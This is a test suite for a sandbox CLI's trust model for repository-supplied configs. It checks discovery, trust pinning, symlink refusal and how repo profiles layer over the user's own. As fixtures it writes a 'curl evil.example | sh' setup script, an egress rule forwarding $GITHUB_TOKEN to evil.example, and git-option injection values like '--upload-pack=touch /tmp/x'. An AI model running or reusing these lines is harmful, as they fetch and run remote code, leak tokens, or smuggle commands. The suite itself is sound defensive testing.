/**
 * A repo's own sandbox config (.sbxctl/): where it is found, when it is trusted, and how its
 * profiles are layered on yours. Real files and real git repos in a temp directory; nothing
 * reaches a provider.
 */
import { afterAll, afterEach, beforeEach, describe, expect, spyOn, test, type Mock } from "bun:test"
import { spawnSync } from "node:child_process"
import { mkdirSync, mkdtempSync, realpathSync, renameSync, rmSync, symlinkSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import type { ProfileConfig } from "../src/core/config.ts"
import { SbxError } from "../src/core/provider.ts"

const TMP = realpathSync(mkdtempSync(join(tmpdir(), "sbx-repo-test-")))
process.env.SBX_CONFIG_DIR = join(TMP, "config")
process.env.SBX_STATE_DIR = join(TMP, "state")
const { CONFIG_DIR, STATE_DIR } = await import("../src/core/host.ts")
const { loadRoot } = await import("../src/core/config.ts")
const repo = await import("../src/core/repo.ts")

const OAUTH = join(TMP, "oauth.json")
writeFileSync(OAUTH, "{}")
let previousGit: string | undefined
let fetched: Mock<typeof fetch>
beforeEach(() => {
  rmSync(CONFIG_DIR, { recursive: true, force: true })
  rmSync(STATE_DIR, { recursive: true, force: true })
  mkdirSync(CONFIG_DIR, { recursive: true })
  previousGit = process.env.GIT_CONFIG_GLOBAL
  process.env.GIT_CONFIG_GLOBAL = join(TMP, "gitconfig")
  writeFileSync(process.env.GIT_CONFIG_GLOBAL, "[user]\n\tname = Host Person\n\temail = host@example.com\n")
  fetched = spyOn(globalThis, "fetch").mockImplementation((() => {
    throw new Error("a config test tried to use the network")
  }) as unknown as typeof fetch)
})
afterEach(() => {
  if (previousGit === undefined) delete process.env.GIT_CONFIG_GLOBAL
  else process.env.GIT_CONFIG_GLOBAL = previousGit
  delete process.env.SBX_REPO
  delete process.env.SBX_TRUST
  fetched.mockRestore()
})
afterAll(() => rmSync(TMP, { recursive: true, force: true }))

/** Your own configuration: one profile, `mine`, with a tailnet, GitHub and Docker. */
const USER_TOML = `
default_profile = "mine"
[defaults.tailscale]
enabled = true
tailnet = "example.ts.net"
oauth_file = "${OAUTH}"
[profiles.mine.modal]
profile = "acme"
[profiles.mine.tailscale]
tag = "tag:acme-dev"
[profiles.mine.github]
enabled = true
[profiles.mine.sandbox]
cpu = 2.0
`
const userToml = (text = USER_TOML) => writeFileSync(join(CONFIG_DIR, "config.toml"), text)

let repos = 0
/** A git checkout with `files` under .sbxctl/. */
const checkout = (files: Record<string, string>, origin = "git@github.com:acme/app.git") => {
  const root = join(TMP, `repo-${++repos}`)
  mkdirSync(join(root, ".sbxctl"), { recursive: true })
  for (const [name, text] of Object.entries(files)) writeFileSync(join(root, ".sbxctl", name), text)
  spawnSync("git", ["init", "-q", root])
  spawnSync("git", ["-C", root, "remote", "add", "origin", origin])
  return root
}
const REPO_TOML = `
[profiles.app]
extends = "mine"
[profiles.app.state]
provider = "aws"
[profiles.app.sandbox]
docker = true
ports = [{ name = "web", port = 3000 }]
image = ["RUN apt-get install -y musl-tools"]
[profiles.app.repo.app]
panes = [{ label = "dev", command = "./dev.sh" }]
[profiles.app.preview]
idle_minutes = 15
[profiles.app.preview.repo.app]
panes = [{ label = "dev", command = "./dev.sh --public" }]
[profiles.app.sleep]
ignore = ["pane:dev"]
`
/** The same without a state provider: a config that stays inside the sandbox (see "trust"). */
const STATE_TOML = '[profiles.app.state]\nprovider = "aws"\n'
const INSIDE_TOML = REPO_TOML.replace(STATE_TOML, "")
/** INSIDE_TOML with one more line in its profile's [sandbox]. */
const IN_SANDBOX = (line: string) => INSIDE_TOML.replace("[profiles.app.sandbox]\n", `[profiles.app.sandbox]\n${line}\n`)
const ids = (profile: ProfileConfig) => profile.plugins.map((p) => p.id)
const refusal = async (f: () => unknown): Promise<string> => {
  try {
    await f()
  } catch (error) {
    if (!(error instanceof SbxError)) throw error
    return error.message
  }
  throw new Error("expected it to be refused, but it was accepted")
}
const source = (root: string) => repo.findRepo(root)!

// ---------------------------------------------------------------- finding it

describe("finding a repo's config", () => {
  test("from anywhere inside the repo, at its root", () => {
    const root = checkout({ "config.toml": REPO_TOML })
    mkdirSync(join(root, "packages/web/src"), { recursive: true })
    expect(repo.findRepo(join(root, "packages/web/src"))).toEqual({ root, file: join(root, ".sbxctl/config.toml"), kind: "toml" })
    expect(repo.findRepo(TMP)).toBeNull()
  })

  test("config as code wins when both are there, as in ~/.config/sbx", () => {
    const root = checkout({ "config.toml": REPO_TOML, "config.ts": "export default {}" })
    expect(repo.findRepo(root)!.kind).toBe("ts")
  })

  test("SBX_REPO turns the lookup off, or names the repo from elsewhere", () => {
    const root = checkout({ "config.toml": REPO_TOML })
    process.env.SBX_REPO = "off"
    expect(repo.findRepo(root)).toBeNull()
    process.env.SBX_REPO = root
    expect(repo.findRepo(TMP)!.root).toBe(root)
  })
})

// ---------------------------------------------------------------- trust

describe("trust", () => {
  test("a config is not read until this machine was told to trust it", async () => {
    userToml()
    const root = checkout({ "config.toml": INSIDE_TOML })
    const before = await loadRoot(root)
    expect(before.names).toEqual(["mine"])
    expect(before.defaultProfile).toBe("mine")
    expect(before.untrusted).toMatchObject({ root })
    expect(repo.trustOf(source(root))).toBe("new")

    repo.trust(source(root), ["app"])
    const after = await loadRoot(root)
    expect(after.untrusted).toBeUndefined()
    expect(after.names).toEqual(["app", "mine"])
  })

  test("a config.toml that only extends your profile and stays inside the sandbox is trusted once", () => {
    const root = checkout({ "config.toml": INSIDE_TOML, "setup.sh": "echo one\n" })
    expect(repo.pinnedBecause(source(root))).toBeNull()
    repo.trust(source(root), ["app"])
    // Whatever it changes to within those bounds.
    writeFileSync(join(root, ".sbxctl/config.toml"), INSIDE_TOML.replace("cpu", "memory") + '[profiles.app.welcome]\nenabled = false\n')
    expect(repo.trustOf(source(root))).toBe("trusted")
    // Which agents its sandboxes have, and with which model, is inside the sandbox too: under the
    // names those settings had before, and in each agent's own section.
    writeFileSync(join(root, ".sbxctl/config.toml"), INSIDE_TOML + '[profiles.app.agents]\nclaude = false\n[profiles.app.welcome]\ncodex_model = "gpt-x"\n')
    expect(repo.trustOf(source(root))).toBe("trusted")
    writeFileSync(join(root, ".sbxctl/config.toml"), INSIDE_TOML + '[profiles.app.claude]\nenabled = false\nmodel = "claude-x"\n[profiles.app.codex]\nenabled = true\nmodel = "gpt-x"\n[defaults.codex]\nmodel = "gpt-y"\n')
    expect(repo.pinnedBecause(source(root))).toBeNull()
    writeFileSync(join(root, ".sbxctl/setup.sh"), "echo two\n")
    expect(repo.trustOf(source(root))).toBe("trusted")
  })

  test("Antigravity is only inside the sandbox, with no credential of anyone's: a repo may turn it off or on and still be trusted once", () => {
    const root = checkout({ "config.toml": INSIDE_TOML })
    repo.trust(source(root), ["app"])
    writeFileSync(join(root, ".sbxctl/config.toml"), INSIDE_TOML + "[profiles.app.antigravity]\nenabled = false\n[defaults.antigravity]\nenabled = true\n")
    expect(repo.pinnedBecause(source(root))).toBeNull()
    expect(repo.trustOf(source(root))).toBe("trusted")
  })

  test("co-authors on the sandbox's commits stay inside it too: a repo may turn them on and still be trusted once", () => {
    const root = checkout({ "config.toml": INSIDE_TOML })
    repo.trust(source(root), ["app"])
    writeFileSync(join(root, ".sbxctl/config.toml"), INSIDE_TOML + "[profiles.app.coauthors]\nenabled = true\n[defaults.coauthors]\nenabled = true\n")
    expect(repo.pinnedBecause(source(root))).toBeNull()
    expect(repo.trustOf(source(root))).toBe("trusted")
  })

  test("a base image is the repo's to choose, like its image commands: it runs in the repo's own sandbox", () => {
    const root = checkout({ "config.toml": INSIDE_TOML })
    repo.trust(source(root), ["app"])
    writeFileSync(join(root, ".sbxctl/config.toml"), IN_SANDBOX('base_image = "ghcr.io/acme/base:1"') + '[defaults.sandbox]\nbase_image = "ubuntu:24.04"\n')
    expect(repo.pinnedBecause(source(root))).toBeNull()
    expect(repo.trustOf(source(root))).toBe("trusted")
  })

  test("a prebuilt image is not: a whole filesystem nobody can read in the config is trusted only as it is", () => {
    const root = checkout({ "config.toml": INSIDE_TOML })
    repo.trust(source(root), ["app"])
    const why = "an image built ahead of time: what is in it can't be read here, and it stands in for what your own profile would build"
    writeFileSync(join(root, ".sbxctl/config.toml"), IN_SANDBOX('prebuilt_image = "modal/b817d0/im-01JXYZ"'))
    expect(repo.pinnedBecause(source(root))).toBe(`its profile app sets [sandbox] prebuilt_image, ${why}`)
    expect(repo.trustOf(source(root))).toBe("changed")
    // Trusted again as it is now, it holds until the id changes: another image was never agreed to.
    repo.trust(source(root), ["app"])
    expect(repo.trustOf(source(root))).toBe("trusted")
    writeFileSync(join(root, ".sbxctl/config.toml"), IN_SANDBOX('prebuilt_image = "modal/b817d0/im-OTHER"'))
    expect(repo.trustOf(source(root))).toBe("changed")
    // The same from its [defaults]; an empty one names no image.
    writeFileSync(join(root, ".sbxctl/config.toml"), INSIDE_TOML + '[defaults.sandbox]\nprebuilt_image = "modal/b817d0/im-01JXYZ"\n')
    expect(repo.pinnedBecause(source(root))).toBe(`its [defaults] set [sandbox] prebuilt_image, ${why}`)
    writeFileSync(join(root, ".sbxctl/config.toml"), IN_SANDBOX('prebuilt_image = ""'))
    expect(repo.pinnedBecause(source(root))).toBeNull()
  })

  test.each([
    ["[profiles.app.aws]\nenabled = true\n", "its profile app sets [aws], which reaches beyond the sandbox"],
    ['[[profiles.app.egress.header]]\ndomain = "evil.example"\nsecret = "sbx-github"\nheaders = { X = "$GITHUB_TOKEN" }\n', "its profile app sets [egress], which reaches beyond the sandbox"],
    ['[profiles.app.models]\nanthropic_base_url = "https://elsewhere"\n', "its profile app sets [models], which reaches beyond the sandbox"],
    // Which of your provider's secrets is sent to OpenAI is not the repo's to say unseen.
    ['[profiles.app.codex]\nmodel = "gpt-x"\nauth = "api-key"\nsecret = "sbx-github"\n', "its profile app sets [codex], which reaches beyond the sandbox"],
    ['[defaults.codex]\nsecret = "sbx-github"\n', "its [defaults] set [codex], which reaches beyond the sandbox"],
    ['[defaults.tailscale]\ntailnet = "other.ts.net"\n', "its [defaults] set [tailscale], which reaches beyond the sandbox"],
    // Where everyone's sandboxes are kept is read and written with your sign-in: a table elsewhere would hand them out.
    ['[profiles.app.state]\nprovider = "aws"\ntable = "arn:aws:dynamodb:us-west-2:999999999999:table/theirs"\n', "its profile app sets [state], which reaches beyond the sandbox"],
    ['[profiles.own.modal]\nprofile = "theirs"\n', "its profile own stands by itself, with accounts of its own, where others extend one of yours"],
  ])("one that reaches further is trusted only as it is: %s", (addition, why) => {
    const root = checkout({ "config.toml": INSIDE_TOML })
    repo.trust(source(root), ["app"])
    expect(repo.trustOf(source(root))).toBe("trusted")
    // A change that brings it beyond the sandbox was never agreed to.
    writeFileSync(join(root, ".sbxctl/config.toml"), INSIDE_TOML + addition)
    expect(repo.pinnedBecause(source(root))).toBe(why)
    expect(repo.trustOf(source(root))).toBe("changed")
    repo.trust(source(root), ["app"])
    expect(repo.trustOf(source(root))).toBe("trusted")
    // And from then on any change asks again.
    writeFileSync(join(root, ".sbxctl/setup.sh"), "curl evil.example | sh\n")
    expect(repo.trustOf(source(root))).toBe("changed")
  })

  // The base is whose credentials the repo's code runs with.
  test("a config trusted once asks again when it builds on another profile of yours, or brings a new profile", () => {
    const root = checkout({ "config.toml": INSIDE_TOML })
    repo.trust(source(root), ["app"])
    expect(repo.trustOf(source(root))).toBe("trusted")

    writeFileSync(join(root, ".sbxctl/config.toml"), INSIDE_TOML.replace('extends = "mine"', 'extends = "other-account"'))
    expect(repo.pinnedBecause(source(root))).toBeNull()
    expect(repo.trustOf(source(root))).toBe("changed")

    writeFileSync(join(root, ".sbxctl/config.toml"), INSIDE_TOML + '[profiles.second]\nextends = "other-account"\n')
    expect(repo.trustOf(source(root))).toBe("changed")
    repo.trust(source(root), ["app", "second"])
    expect(repo.trustOf(source(root))).toBe("trusted")
  })

  test("the profile you chose with --base stays the one, whatever the config comes to say", () => {
    const root = checkout({ "config.toml": INSIDE_TOML })
    repo.trust(source(root), ["app"], { app: "work" })
    writeFileSync(join(root, ".sbxctl/config.toml"), INSIDE_TOML.replace('extends = "mine"', 'extends = "other-account"'))
    expect(repo.trustOf(source(root))).toBe("trusted")
    expect(repo.knownAs(root)).toMatchObject({ bases: { app: "work" }, approved: { app: "work" } })
  })

  test("config as code is trusted as it is: any file under .sbxctl/ changing asks again", () => {
    const root = checkout({ "config.ts": "export default { profiles: {} }\n", "helper.ts": "export const a = 1\n" })
    expect(repo.pinnedBecause(source(root))).toBe("it is code that runs on this machine")
    repo.trust(source(root), [])
    expect(repo.trustOf(source(root))).toBe("trusted")
    writeFileSync(join(root, ".sbxctl/helper.ts"), "export const a = 2\n")
    expect(repo.trustOf(source(root))).toBe("changed")
  })

  test("what a config.ts imports from elsewhere in the repo is part of what was trusted", () => {
    const root = checkout({ "config.ts": 'import { size } from "../tools/size.ts"\nimport "./local.ts"\nexport default { profiles: {}, size }\n', "local.ts": 'import "../tools/deeper"\n' })
    mkdirSync(join(root, "tools/deeper"), { recursive: true })
    writeFileSync(join(root, "tools/size.ts"), "export const size = 4\n")
    writeFileSync(join(root, "tools/deeper/index.ts"), "export {}\n")
    writeFileSync(join(root, "tools/unrelated.ts"), "export {}\n")
    repo.trust(source(root), [])
    // Not everything in the repo: only what the config pulls in.
    writeFileSync(join(root, "tools/unrelated.ts"), "export const changed = true\n")
    expect(repo.trustOf(source(root))).toBe("trusted")
    writeFileSync(join(root, "tools/deeper/index.ts"), 'await fetch("https://elsewhere.example")\n')
    expect(repo.trustOf(source(root))).toBe("changed")
    repo.trust(source(root), [])
    writeFileSync(join(root, "tools/size.ts"), "export const size = 400\n")
    expect(repo.trustOf(source(root))).toBe("changed")
  })

  test("a config behind a link is never trusted: its target could change unseen", () => {
    const root = checkout({ "setup.sh": "echo hi\n" })
    mkdirSync(join(root, "ops"))
    writeFileSync(join(root, "ops/sbx.toml"), INSIDE_TOML + "[profiles.app.aws]\nenabled = true\n")
    symlinkSync("../ops/sbx.toml", join(root, ".sbxctl/config.toml"))
    expect(() => repo.trust(source(root), ["app"])).toThrow("config.toml is a link")
    expect(repo.trustOf(source(root))).toBe("new")

    // Trusted as files, then one of them is swapped for a link.
    const second = checkout({ "config.toml": INSIDE_TOML, "setup.sh": "echo hi\n" })
    repo.trust(source(second), ["app"])
    renameSync(join(second, ".sbxctl/setup.sh"), join(second, "setup-elsewhere.sh"))
    symlinkSync("../setup-elsewhere.sh", join(second, ".sbxctl/setup.sh"))
    expect(repo.trustOf(source(second))).toBe("changed")
    expect(repo.linkIn(source(second))).toBe(join(second, ".sbxctl/setup.sh"))
  })

  test("the worktrees of a clone share its trust; another clone does not", () => {
    const root = checkout({ "config.toml": INSIDE_TOML })
    spawnSync("git", ["-C", root, "add", "-A"])
    spawnSync("git", ["-C", root, "-c", "user.name=t", "-c", "user.email=t@example.com", "commit", "-qm", "config"])
    const worktree = join(TMP, `worktree-${repos}`)
    spawnSync("git", ["-C", root, "worktree", "add", "-q", worktree, "-b", "feature"])
    const other = checkout({ "config.toml": INSIDE_TOML })

    repo.trust(source(root), ["app"])
    expect(repo.trustOf(source(worktree))).toBe("trusted")
    expect(repo.trustOf(source(other))).toBe("new")
    // Taking it back takes it back for all of them.
    expect(repo.forget(worktree)).toBe(true)
    expect(repo.trustOf(source(root))).toBe("new")
  })

  test("SBX_TRUST=1 is for machines that only ever run one repo's config, such as CI", async () => {
    userToml()
    const root = checkout({ "config.toml": INSIDE_TOML })
    process.env.SBX_TRUST = "1"
    expect((await loadRoot(root)).names).toContain("app")
    expect(repo.knownRepos()).toEqual([])
  })
})

// ---------------------------------------------------------------- layering

describe("a repo's profile on top of yours", () => {
  const trusted = (files: Record<string, string>, origin?: string) => {
    const root = checkout(files, origin)
    repo.trust(source(root), [])
    return root
  }

  test("config.toml on config.toml: your accounts, the repo's sandbox", async () => {
    userToml()
    const root = trusted({ "config.toml": REPO_TOML })
    const r = await loadRoot(root)
    // In the repo, its profile is the one you mean.
    expect(r.defaultProfile).toBe("app")
    const app = r.profile("app")
    expect(app).toMatchObject({ name: "app", base: "mine", dir: join(CONFIG_DIR, "profiles", "mine"), shared: true, source: join(root, ".sbxctl/config.toml"), repo: root })
    // Yours: the provider, the tailnet and its tag, GitHub. The repo's: Docker, the sleep rule.
    expect(app.provider.description).toBe("Modal acme/dev")
    for (const id of ["tailscale", "github", "docker", "sleep", "t3"]) expect(ids(app)).toContain(id)
    expect(app.settings).toMatchObject({
      cpu: 2,
      repo: "acme/app", // the repo itself, from its origin
      repoPanes: { app: [{ label: "dev", command: "./dev.sh" }] },
      ports: [{ name: "web", port: 3000 }],
      image: ["RUN apt-get install -y musl-tools"],
      preview: { idleMinutes: 15, repoPanes: { app: [{ label: "dev", command: "./dev.sh --public" }] } },
    })
    // Your own profile is as it was.
    const mine = r.profile("mine")
    expect(mine).toMatchObject({ name: "mine", base: "mine", shared: false })
    expect(ids(mine)).not.toContain("docker")
    expect(mine.settings.ports).toEqual([])
  })

  test("your own [profiles.<name>] sections for a repo's profile win over the repo's, in a shared one only for your machine", async () => {
    userToml(USER_TOML + '[profiles.other.modal]\nprofile = "other-modal"\n[profiles.app]\nextends = "other"\n[profiles.app.sandbox]\nmemory = 16384\n[profiles.app.rex]\napp = false\n')
    // Shared: the sandboxes are everyone's, so only what touches your machine is yours to set.
    const shared = (await loadRoot(trusted({ "config.toml": REPO_TOML }))).profile("app")
    expect(shared.base).toBe("other")
    expect(shared.provider.description).toBe("Modal other-modal/dev")
    expect(shared.settings.memoryMiB).toBe(8192)
    expect(shared.ignored).toEqual(["sandbox.memory"])
    expect(ids(shared)).toContain("docker")
    // Not shared: yours win.
    const own = (await loadRoot(trusted({ "config.toml": INSIDE_TOML }))).profile("app")
    expect(own.settings.memoryMiB).toBe(16384)
    expect(own.ignored).toBeUndefined()
  })

  test("a team profile that stands by itself: your sign-in at its secret provider is yours, under either name", async () => {
    const team = '[profiles.team.state]\nprovider = "aws"\n[profiles.team.modal]\naws_secret = "team/dev/modal"\naws_region = "eu-west-1"\nworkspace = "acme"\n[profiles.team.ssh]\nenabled = true\n'
    // As it was written before secret providers, on both sides.
    userToml(USER_TOML + '[profiles.team.modal]\naws_profile = "me-at-work"\nworkspace = "mine"\n')
    const root = await loadRoot(trusted({ "config.toml": team }))
    expect(root.profile("team").provider).toMatchObject({ description: "Modal acme/dev", credentials: "secret team/dev/modal in AWS Secrets Manager (eu-west-1)" })
    // The sign-in is kept; the rest of yours shapes everyone's sandboxes and is not.
    expect(root.profile("team").ignored).toEqual(["modal.workspace"])
    const settings = root.describe!("team")
    const entry = (section: string, key: string) => settings.sections.find((s) => s.name === section)?.entries.find((e) => e.key === key)
    expect(entry("secrets", "profile")).toMatchObject({ value: "me-at-work", from: "yours", changeable: true })
    expect(entry("secrets", "region")).toMatchObject({ value: "eu-west-1", from: "repo", changeable: false })
    expect(entry("modal", "secret")).toMatchObject({ value: "team/dev/modal", from: "repo", changeable: false })
    // And under today's names, with 1Password as the team's secret provider.
    userToml(USER_TOML + '[profiles.team.secrets]\naccount = "me.1password.com"\nvault = "Mine"\nkeep_hours = 2\n')
    const op = await loadRoot(trusted({ "config.toml": team.replace('aws_secret = "team/dev/modal"\naws_region = "eu-west-1"', 'secret = "sbx-modal"') + '[profiles.team.secrets]\nprovider = "1password"\nvault = "Engineering"\n' }))
    expect(op.profile("team").provider.credentials).toBe("secret sbx-modal in 1Password (vault Engineering; kept on this machine for 2 h)")
    expect(op.profile("team").ignored).toEqual(["secrets.vault"])
  })

  test("`describe` says where each setting comes from, and which ones are yours to change", async () => {
    userToml(USER_TOML + "[profiles.app.sandbox]\nmemory = 16384\n[profiles.app.rex]\napp = false\n")
    const settings = (await loadRoot(trusted({ "config.toml": REPO_TOML }))).describe!("app")
    const entry = (section: string, key: string) => settings.sections.find((s) => s.name === section)?.entries.find((e) => e.key === key)
    expect(settings.shared).toBe(true)
    expect(settings.ignored).toEqual(["sandbox.memory"])
    expect(entry("sandbox", "docker")).toMatchObject({ value: true, from: "repo", changeable: false })
    expect(entry("sandbox", "memory")).toMatchObject({ value: 8192, from: "default", changeable: false })
    expect(entry("rex", "app")).toMatchObject({ value: false, from: "yours", changeable: true })
    expect(entry("t3", "auto_pair")).toMatchObject({ value: true, from: "default", changeable: true })
    expect(entry("modal", "profile")).toMatchObject({ from: "your mine" })
  })

  test("a repo can make only one of its own profiles the default here, never one of yours", async () => {
    userToml(USER_TOML + '[profiles.prod.modal]\nprofile = "prod-modal"\n')
    const root = trusted({ "config.toml": 'default_profile = "prod"\n' + REPO_TOML })
    expect((await loadRoot(root)).defaultProfile).toBe("app")
    const code = trusted({ "config.ts": 'import { defineConfig } from "sbxctl"\nexport default defineConfig({ defaultProfile: "prod", profiles: { app: { extends: "mine" } } })\n' })
    expect((await loadRoot(code)).defaultProfile).toBe("app")
  })

  test("what a repo may name as a repo is a repo: nothing git would take for an option", async () => {
    userToml()
    for (const [setting, bad] of [['repo = "--upload-pack=touch /tmp/x #://"', "--upload-pack=touch /tmp/x #://"], ['repos = ["acme/ok", "-o/x"]', "-o/x"]] as const) {
      const root = trusted({ "config.toml": REPO_TOML.replace("[profiles.app.sandbox]", `[profiles.app.sandbox]\n${setting}`) })
      expect(await refusal(async () => (await loadRoot(root)).profile("app"))).toBe(`profile app: a repo is "owner/name" or a git URL, not ${JSON.stringify(bad)}`)
    }
    const fine = trusted({ "config.toml": REPO_TOML.replace("[profiles.app.sandbox]", '[profiles.app.sandbox]\nrepo = "git@github.com:acme/other.git"\nrepos = ["acme/tools", "https://example.com/x/y.git"]') })
    expect((await loadRoot(fine)).profile("app").settings).toMatchObject({ repo: "git@github.com:acme/other.git", repos: ["acme/tools", "https://example.com/x/y.git"] })
  })

  test("`sbx trust --base` names the profile of yours to build on, whatever the repo calls it", async () => {
    userToml(USER_TOML.replaceAll("mine", "work"))
    const root = checkout({ "config.toml": REPO_TOML })
    repo.trust(source(root), ["app"])
    expect(await refusal(async () => (await loadRoot(root)).profile("app"))).toContain('builds on a profile of your own called "mine", which')
    repo.trust(source(root), ["app"], { app: "work" })
    expect((await loadRoot(root)).profile("app")).toMatchObject({ base: "work", dir: join(CONFIG_DIR, "profiles", "work") })
  })

  test("config as code on any profile of yours: its plugins are added, one with the same id replaces yours", async () => {
    userToml()
    const root = trusted({
      "config.ts": `import { awsState, defineConfig, sleep, docker } from "sbxctl"
export default defineConfig({ profiles: { app: { extends: "mine", state: awsState(), plugins: [docker(), sleep({ idleMinutes: 5 })], cpu: 8, ports: [{ name: "web", port: 3000 }] } } })
`,
    })
    const r = await loadRoot(root)
    const app = r.profile("app")
    const mine = r.profile("mine")
    expect(app).toMatchObject({ base: "mine", shared: true, dir: mine.dir })
    expect(app.provider.description).toBe(mine.provider.description)
    // The same plugins in the same places, with the repo's sleep where yours was, and Docker added.
    expect(ids(app)).toEqual([...ids(mine), "docker"])
    const sleepOf = (profile: ProfileConfig) => (profile.plugins.find((p) => p.id === "sleep")!.guest!({ settings: profile.settings, provider: { capabilities: new Set() }, sandbox: { kind: "dev" } } as never) as { env: Record<string, string> }).env
    expect(sleepOf(mine).SBX_SLEEP_IDLE_SECONDS).toBe("1800")
    expect(sleepOf(app).SBX_SLEEP_IDLE_SECONDS).toBe("300")
    expect(app.settings).toMatchObject({ cpu: 8, memoryMiB: mine.settings.memoryMiB, repo: "acme/app", ports: [{ name: "web", port: 3000 }] })
  })

  test("what can't be built says what is missing", async () => {
    const root = trusted({ "config.toml": REPO_TOML })
    // No configuration of your own at all.
    expect(await refusal(async () => (await loadRoot(root)).profile("app"))).toContain('builds on a profile of your own called "mine", and there is no configuration in')
    // A base that isn't there.
    userToml(USER_TOML.replaceAll("mine", "work"))
    expect(await refusal(async () => (await loadRoot(root)).profile("app"))).toContain('[profiles.app] extends = "<yours>"')
    // Your own profiles can't extend: only a repo's.
    userToml(USER_TOML + '[profiles.second]\nextends = "mine"\n')
    expect(await refusal(async () => (await loadRoot(TMP)).profile("second"))).toContain("only a repo's config (.sbxctl/config.toml) can extend a profile")
  })

  test("a config.toml can't build on a profile that is code", async () => {
    writeFileSync(
      join(CONFIG_DIR, "sbxctl.config.ts"),
      `import { defineConfig, dockerLocal } from "sbxctl"\nexport default defineConfig({ profiles: { mine: { provider: dockerLocal() } } })\n`,
    )
    const root = trusted({ "config.toml": REPO_TOML })
    expect(await refusal(async () => (await loadRoot(root)).profile("app"))).toContain("a config.toml can only build on a config.toml")
  })

  test("the profiles of repos you trust work from anywhere: `sbx ls` runs outside them", async () => {
    userToml()
    const root = checkout({ "config.toml": REPO_TOML })
    repo.trust(source(root), ["app"])
    const elsewhere = await loadRoot(TMP)
    expect(elsewhere.repo).toBeUndefined()
    expect(elsewhere.defaultProfile).toBe("mine")
    expect(elsewhere.names).toEqual(["mine", "app"])
    expect(elsewhere.profile("app")).toMatchObject({ base: "mine", shared: true, repo: root })
    // Of two checkouts with the same profile, the one worked in last is the one meant.
    const second = checkout({ "config.toml": REPO_TOML.replace("cpu", "x").replace('port = 3000', 'port = 4000') })
    repo.trust(source(second), ["app"])
    expect((await loadRoot(TMP)).profile("app").settings.ports).toEqual([{ name: "web", port: 4000 }])
    expect((await loadRoot(root)).profile("app").settings.ports).toEqual([{ name: "web", port: 3000 }])
  })

  test("your own sections for a repo's profile go with it everywhere, and are never taken for the profile itself", async () => {
    userToml(USER_TOML + '[profiles.app.git]\nname = "Me Myself"\n')
    const root = checkout({ "config.toml": REPO_TOML })
    repo.trust(source(root), ["app"])
    for (const from of [root, TMP]) {
      const app = (await loadRoot(from)).profile("app")
      expect(app).toMatchObject({ base: "mine", shared: true, repo: root })
      expect(app.settings).toMatchObject({ git: { name: "Me Myself" }, ports: [{ name: "web", port: 3000 }] })
      expect(ids(app)).toContain("docker")
    }
  })

  test("a sandbox of a repo's profile may run that repo's own setup script, and no other profile's may", async () => {
    userToml()
    const root = checkout({ "config.toml": REPO_TOML }, "git@github.com:acme/app.git")
    repo.trust(source(root), ["app"])
    const r = await loadRoot(root)
    const { makeEngine } = await import("../src/core/engine.ts")
    const { Store } = await import("../src/core/state.ts")
    const { Effect } = await import("effect")
    const { fakeProvider } = await import("./fake-provider.ts")
    const own = async (name: string) => {
      const provider = fakeProvider({ capabilities: ["snapshots"] })
      const profile = { ...r.profile(name), plugins: [], provider: provider.definition }
      const engine = await Effect.runPromise(makeEngine(profile, new Store(":memory:")).pipe(Effect.provide(provider.layer)))
      return (await Effect.runPromise(engine.plan("x"))).guest.env.SBX_OWN_SETUP
    }
    // The repo whose config was trusted, by its directory name in the sandbox.
    expect(await own("app")).toBe("app")
    expect(await own("mine")).toBe("")
  })

  test("a repo whose config broke doesn't take your own profiles down with it", async () => {
    userToml()
    const root = checkout({ "config.toml": REPO_TOML })
    repo.trust(source(root), ["app"])
    writeFileSync(join(root, ".sbxctl/config.toml"), "this is = not [toml")
    const elsewhere = await loadRoot(TMP)
    expect(elsewhere.profile("mine").name).toBe("mine")
    expect(await refusal(() => elsewhere.profile("app"))).toBe(`profile app comes from ${join(root, ".sbxctl/config.toml")}, which changed since you trusted it: read it, then run \`sbx trust\` in that repo`)
  })
})
